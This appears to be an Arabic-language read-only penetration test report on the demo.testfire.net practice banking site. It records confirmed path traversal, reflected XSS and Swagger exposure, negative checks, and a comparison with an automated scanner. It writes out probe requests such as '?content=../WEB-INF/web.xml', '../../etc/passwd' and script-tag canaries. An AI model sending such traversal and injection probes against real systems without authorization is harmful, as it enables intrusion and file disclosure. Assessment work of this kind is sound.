# demo.testfire.net — المحاولة 5 من 5 (black-box، read-only)

**التاريخ:** 2026-10-29 · **الوضع:** read-only بالكامل (`GET` فقط) · **pacing:**
~1 طلب/ثانية · **صفر mutation · صفر OAST · صفر 429.**

نقطة البداية: الـ48 مسار من المحاولة 4 + كل فورم/بارامتر ظهر في الـcaptures،
من غير أي قائمة أهداف مسبقة. كل ادّعاء تحت له طلب ورد محفوظ.

---

## 1. Path traversal / قراءة ملفات — **مؤكد**

| الطلب | الرد |
|---|---|
| `GET /index.jsp?content=../WEB-INF/web.xml` | **200** · 14471 بايت · يحتوي `<?xml …?><web-app …>` و`<servlet-name>AltoroAPI</servlet-name>` و`<servlet-class>org.glassfish.jersey.servlet.ServletContainer</servlet-class>` |
| `GET /WEB-INF/web.xml` (مباشر) | **404** · 6922 بايت · مفيش `<web-app` |

**ليه ده دليل قاطع:** محتوى `web.xml` مش أي حاجة حقنّاها في الطلب — فيه أسماء
servlets وclass names من التطبيق. والملف مش متاح مباشرة (404)، فالوصول حصل
عبر `content=../` في `index.jsp`. النوع: **CWE-22** (path traversal → file
disclosure).

**الأثر:** كشف إعدادات التطبيق (servlet/filter mappings، الـAPI servlet). نفس
المدخل بيقرأ أي ملف تحت جذر الـwebapp (مش برّه الجذر: `../../../../etc/passwd`
بيرجع 500).

## 2. Reflected XSS — **مؤكدان**

| # | الطلب | الدليل |
|---|---|---|
| 1 | `GET /index.jsp?content=<b>udjat</b>` | `<p>Failed due to The requested resource (/static/<b>udjat</b>) is not available</p>` — الوسم **خام** جوه `<p>` |
| 2 | `GET /util/serverStatusCheckService.jsp?HostName=<script>udjat</script>` | `Content-Type: text/html` · الجسم `{ "HostName": "<script>udjat</script>", "HostStatus": "OK" }` — السكربت **خام** |
| 3 | `GET /search.jsp?query=udjat"<udjatcanary>` | القيمة رجعت خام في `<p>No results…` (اتأكدت في المحاولة 3) |

**XSS #2 أخطر من شكلها:** الـendpoint مش في الـ48 مسار — اتلقى من قراءة
`checkSiteStatus()` في `/status_check.jsp` اللي بينادي
`util/serverStatusCheckService.jsp?HostName=`. و`Content-Type` بتاع الرد
`text/html`، فأي `<script>` فيه بيتنفّذ في المتصفح.

**ملاحظة:** نفس الصفحة بتعمل `eval('('+responseText+')')` على الرد — sink
إضافي، لكن القيمة اللي بتوصلها ثابتة (`'AltoroMutual'`) مش من الـURL، فمش
مستغلها لوحدها؛ الـXSS المثبت هو انعكاس الـendpoint نفسه.

## 3. Swagger / API spec مكشوف — **مؤكد (info disclosure)**

- `GET /swagger/index.html` → 200 (Swagger UI).
- `GET /swagger/properties.json` → **200 application/json** بدون أي مصادقة.
  OpenAPI 2.0، basePath `/api`، وفيه: `/account`, `/account/{accountNo}`,
  `/account/{accountNo}/transactions`, `/transfer`, `/admin/addUser`,
  `/admin/changePassword`, `/feedback/{feedbackId}` …
- **الـAPI نفسه محمي:** `/api/account`, `/api/account/800000`,
  `/api/feedback/1`, و`Authorization: Bearer null` كلهم **401**
  (`loggedIn=false Please log in first`).

الحكم: كشف خريطة الـAPI (وأسماء عمليات إدارية) بدون مصادقة — **منخفض/متوسط**،
مش تجاوز مصادقة.

## 4. Clickjacking — **دليل جزئي (headers)، الأثر غير مثبت**

`GET /login.jsp`: `X-Frame-Options` **غائب**، `Content-Security-Policy`
**غائب**، `X-Content-Type-Options` **غائب**، `Cache-Control` **غائب**، ومفيش
frame-buster JS. يعني الصفحة قابلة للتأطير. **مش هسجّلها finding مؤكد** لأن
إثبات الأثر محتاج متصفح/تفاعل، والبيئة هنا من غير Playwright.

## 5. الجلسات — **مفحوصة ومرفوضة**

- **Session fixation:** إرسال `Cookie: JSESSIONID=UDJATFIXATION…` على
  `/login.jsp` → السيرفر **أصدر ID جديد** ولم يتبنَّ القيمة. مرفوض.
- الكوكي: `JSESSIONID=…; Path=/; HttpOnly` — مفيش `Secure` (الموقع HTTP أصلًا)
  ومفيش `SameSite`. ملاحظة hygiene مش finding بحد ذاتها.

## 6. فحوصات رجعت سلبية (مسجلة، مش مخفية)

| الفحص | النتيجة |
|---|---|
| `Privacypolicy.jsp?template=../../etc/passwd` | 404 (الصفحة نفسها 404) |
| `default.jsp?content=…` | 404 |
| `survey_questions.jsp?step=<canary>` | 200 · مفيش انعكاس |
| `disclaimer.htm?url=https://udjat.invalid/x` | 200 · مفيش Location ومفيش الرابط → اقتراح open-redirect غير مدعوم |
| `search.jsp?query=test'` vs `test` | 200 · 6974 vs 6973 (فرق علامة الاقتباس) · صفر SQL error → مفيش إشارة SQLi |
| `HostName` مع `\r\n` | السيرفر شال CRLF · مفيش header injection |
| `/api/account` بدون توثيق أو بـ`Bearer null` | 401 |

## 7. مقارنة مع الأداة

| الحقيقة | الأداة |
|---|---|
| XSS على `index.jsp?content` | ✅ اقترحت dalfox على نفس الـparam |
| XSS على `search.jsp?query` | ✅ اقترحت dalfox (بعد إصلاح الـqueue) |
| **Path traversal على `index.jsp?content`** | ❌ مفيش lfi — `_LFI_INPUTS` مش فيها `content` |
| XSS على `util/serverStatusCheckService.jsp` | ❌ الـendpoint مش في الـcrawl (مكتشف من JS يدويًا) |
| Swagger/API spec مكشوف | ❌ مفيش playbook لكشف spec |
| LFI على `Privacypolicy.jsp?template` | ⚠️ اقتراح على صفحة 404 — FP |

## 8. الحالة النهائية للهدف

**مؤكد بدرجة عالية:** path traversal/file read (CWE-22)، reflected XSS ×2
(`index.jsp?content`, `util/serverStatusCheckService.jsp?HostName`)، reflected
XSS على `search.jsp?query`، وكشف Swagger spec.

**غير مؤكد:** clickjacking (دليل headers فقط)، وأي حاجة محتاجة POST
(`sendFeedback`/`cfile`، `/transfer`، `/admin/*`).

**مفحوص ومرفوض:** session fixation، API auth bypass، CRLF، LFI على
Privacypolicy، SQLi على search، open redirect على disclaimer.
